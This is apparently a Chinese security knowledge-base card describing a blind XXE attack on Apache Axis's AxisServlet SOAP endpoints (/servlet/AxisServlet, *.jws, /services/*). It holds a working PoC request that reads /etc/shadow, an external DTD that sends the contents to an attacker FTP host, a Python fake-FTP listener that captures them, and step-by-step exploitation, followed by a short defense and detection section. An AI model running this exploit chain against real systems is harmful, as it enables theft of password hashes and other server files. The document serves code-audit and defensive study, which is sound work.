---
id: web-generic-xxe-axis-servlet-soap-endpoint-ftp-oob
title: AxisServlet SOAP 入口 XXE：web.xml 的 AxisServlet 映射（/servlet/AxisServlet、*.jws、/services/*）即 XML 解析面，外部 DTD + FTP 外带文件
type: scenario
domain: web
path: web/generic/xxe
technique: xxe-axis-servlet-endpoint-ftp-oob
tags:
- web
- xxe
- java
- apache-axis
- axis-servlet
- soap
- code-audit
- oob
- ftp
- external-dtd
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1242
  verified_at: '2026-12-14T10:42:32+08:00'
  notes: 已对照原文与12张截图核对：web.xml 中 AxisServlet 三种映射、/servlet/AxisServlet 可达性、外部 DTD %param3/%exfil + file:///etc/shadow、假 FTP 监听还原 CWD 路径、PASS 带 JDK 版本等环节与原文/截图一致；FTP 换行限制为通用原理补充；PoC 占位化未复跑；原文未标注 Axis 组件版本
url: /docs/web/generic/xxe/web-generic-xxe-axis-servlet-soap-endpoint-ftp-oob/
draft: false
kb_aliases:
- AxisServlet XXE
- Axis XXE
- /services/* XXE
- '*.jws XXE'
- web.xml AxisServlet
- SOAP 入口 XXE
- FTP 外带 /etc/shadow
---

## 一句话结论

审计 Java 系统时，`web.xml` 里 AxisServlet 的 `servlet-mapping`（典型为 `/servlet/AxisServlet`、`*.jws`、`/services/*`）本身就是 XXE 入口线索：任何命中这些 pattern 的 URL 都会把请求体交给 Axis 的 SOAP XML 解析器，即使业务接口看起来不解析 XML；无回显时用外部 DTD 定义嵌套参数实体，把 `/etc/shadow` 等文件内容拼进 FTP 路径，由攻击者自建 FTP 服务的日志外带。

## 原理

- **入口识别**：Axis（SOAP 引擎）以 `AxisServlet` 注册在 `web.xml` 中，常见映射为 `/servlet/AxisServlet`、`*.jws`、`/services/*`。AxisServlet 负责接收并解析 SOAP 请求的 XML，因此这些 URL 是独立于业务代码的 XML 解析面；审计时在 `web.xml` 搜索 `AxisServlet` 的 `servlet-mapping` 即可列出全部可达入口。
- **为什么业务不解析 XML 也能打**：XXE 的 sink 在 AxisServlet 的解析器里，攻击者只需向映射路径 POST 一个 `Content-Type: text/xml` 的 DOCTYPE 载荷，不必经过应用自己的 XML 处理逻辑。
- **无回显外带链**：内联 `<!ENTITY` 会被部分过滤器/长度限制干扰，改用外部 DTD：先 `%sp;` 从攻击者 HTTP 服务器加载 `test.dtd`，其中 `%param3` 定义另一个参数实体 `%exfil`，其值是一条 `ftp://attacker/%data3;` 的 SYSTEM 声明；`%data3` 为 `file:///etc/shadow`。依次展开 `%sp; %param3; %exfil;` 后，解析器向攻击者 FTP 发起请求，文件内容出现在 FTP 路径（CWD）里。
- **为什么用 FTP 而不是 HTTP**：`/etc/shadow` 等多行文件的内容含换行，Java 的 HTTP URL handler 遇到 URL 中的换行会抛 `Illegal character in URL`，而旧版 JDK 的 FTP handler 允许换行随路径发送；FTP 服务端日志因此能拿到逐行内容。
- **附带信息**：Java FTP 客户端匿名登录时 `PASS` 字段带 JDK 版本（本例日志为 `Java1.8.0_181@`），可用来判断目标可用的协议与编码变体。
- **成立边界**：AxisServlet 可达且其 XML 解析器未禁用 DTD/外部实体；目标能出网访问攻击者 HTTP/FTP；内联实体被过滤时外部 DTD 方式仍可用。

## 触发条件

- 目标使用 Axis 的 AxisServlet，`web.xml` 中存在 `/servlet/AxisServlet`、`*.jws`、`/services/*` 等映射且路径可从外部访问。
- AxisServlet 的 XML 解析器允许 DOCTYPE/外部实体（默认或旧版本配置）。
- 目标可出网到攻击者控制的 HTTP 与 FTP 服务；无回显场景。
- 待读文件含换行等 HTTP URL 不允许的字符时，需要 FTP（或编码）外带通道。

## 利用步骤

1. 在 `web.xml` 搜 `AxisServlet` 的 `servlet-mapping`，记录 `/servlet/AxisServlet`、`*.jws`、`/services/*` 等可达 URL。
2. 向其中一个 URL 发送 `Content-Type: text/xml` 的简单外部实体/DNSLog 载荷，确认解析器加载外部 DTD。
3. 在攻击者 HTTP 服务器放置 `test.dtd`：`<!ENTITY % param3 "<!ENTITY % exfil SYSTEM 'ftp://attacker/%data3;'>">`。
4. 发送 DOCTYPE 载荷：定义 `%data3` 为 `file:///etc/shadow`、`%sp` 为远程 DTD，然后 `%sp; %param3; %exfil;`。
5. 在攻击者主机运行假 FTP 服务（监听 21），从 `USER/PASS/CWD` 日志还原文件内容与 JDK 版本。
6. 若内联实体被替换/过滤，坚持走外部 DTD 路径；若 FTP 不可用，按 JDK 版本尝试 HTTP 编码或错误回显变体。

## PoC

```http
POST /xxx/servlet/AxisServlet HTTP/1.1
Host: target
Content-Type: text/xml
Content-Length: 159

<?xml version="1.0"?>
<!DOCTYPE r [
<!ENTITY % data3 SYSTEM "file:///etc/shadow">
<!ENTITY % sp SYSTEM "http://Your_IP/test.dtd">
%sp;
%param3;
%exfil;
]>
```

攻击者 HTTP 服务器上的 `test.dtd`：

```
<!ENTITY % param3 "<!ENTITY % exfil SYSTEM 'ftp://Your_IP/%data3;'>">
```

假 FTP 服务（监听 21，把 CWD 路径当作外带内容打印）：

```python
import socket
s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(('0.0.0.0', 21)); s.listen(1)
conn, addr = s.accept()
conn.sendall(b'220 XXE-FTP\r\n')
while True:
    data = conn.recv(1024).decode(errors='replace')
    if not data:
        break
    conn.sendall(b'331 password please\r\n' if 'USER' in data else b'230 more data please!\r\n')
    if data.startswith('CWD'):
        print(data.replace('CWD ', '/', 1).strip())  # 文件内容在 CWD 路径中
    if data.startswith('RETR') or data.startswith('QUIT'):
        break
```

说明：载荷与 DTD 按原文整理，URL 与路径做了占位化；原文在目标上成功外带到 `/etc/shadow` 行，未本地复跑。

## 变体与关联

- 变体：同一入口也可用 HTTP 外带（目标文件无换行时）或 DNSLog 验证；Axis2 的 `/services/*` 是另一套 servlet，需按版本单独确认解析器配置。
- 关联：FTP 外带的换行限制与 JDK 版本差异见 [[web-generic-xxe-java-ftp-oob-jdk-version]]；盲 XXE 通用外带链见 [[web-generic-xxe-oob-exfil]]；Java 解析器审计面见 [[web-generic-xxe-java-parser-api-audit-seven-sinks]]；同类组件入口卡见 [[web-generic-xxe-peoplesoft-psigw-listening-connectors]]、[[web-generic-xxe-crmeb-java-wechat-webhook-saxreader]]。
- 边界：AxisServlet 解析器禁用 DTD/外部实体、目标不出网或 FTP 被阻断时，该链不成立。

## 检测与防御

- 组件侧：升级 Axis 并按解析器加固（`disallow-doctype-decl`、关闭 external-general/parameter-entities、关闭 XInclude）；在 AxisServlet 入口统一拒绝含 DOCTYPE 的请求体。
- 审计侧：把 `web.xml` 中 AxisServlet 的全部 `url-pattern` 纳入 XML 入口清单，逐条验证是否可外网访问与是否禁用外部实体。
- 网络侧：限制服务器出站 HTTP/FTP/DNS，监控异常 FTP 连接与 URL 中携带文件内容的请求。
- 检测特征：`/servlet/AxisServlet`、`*.jws`、`/services/*` 路径上出现带 DOCTYPE/ENTITY 的 POST；进程发起 `ftp://` 连接且路径含换行/文件内容。
